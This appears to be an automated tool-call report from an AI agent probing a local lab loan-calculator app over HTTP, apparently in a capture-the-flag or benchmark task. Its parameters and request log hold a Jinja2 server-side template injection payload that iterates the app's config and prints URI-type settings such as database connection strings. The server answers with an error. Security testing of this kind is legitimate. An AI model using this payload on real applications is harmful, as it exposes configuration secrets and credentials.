# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-16
- **Identifier**: uri_key_value_print
- **Call ID**: 3JDVWvtPHA7TjhwqUYBsMW7MuEK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%for k in config%}{%if 'URI' in k%}{%print(('%(' ~ k ~ ')s' % config))%}{%endif%}{%endfor%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (454 bytes):
GET /total_loan_payments?principal=%7B%25for+k+in+config%25%7D%7B%25if+%27URI%27+in+k%25%7D%7B%25print%28%28%27%25%28%27+~+k+~+%27%29s%27+%25+config%29%29%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 146ns, connect: 184.316µs, server: 5.603635ms, total: 6.295603ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-317690712.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 06:47:41 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Type: text/html; charset=utf-8
  10 | Content-Length: 48
  11 | 
  12 > Computed `loan_principal` value is not a number.
                  ^~~~~~~~~~~~~~~                      

``````````

## STDERR

(empty)
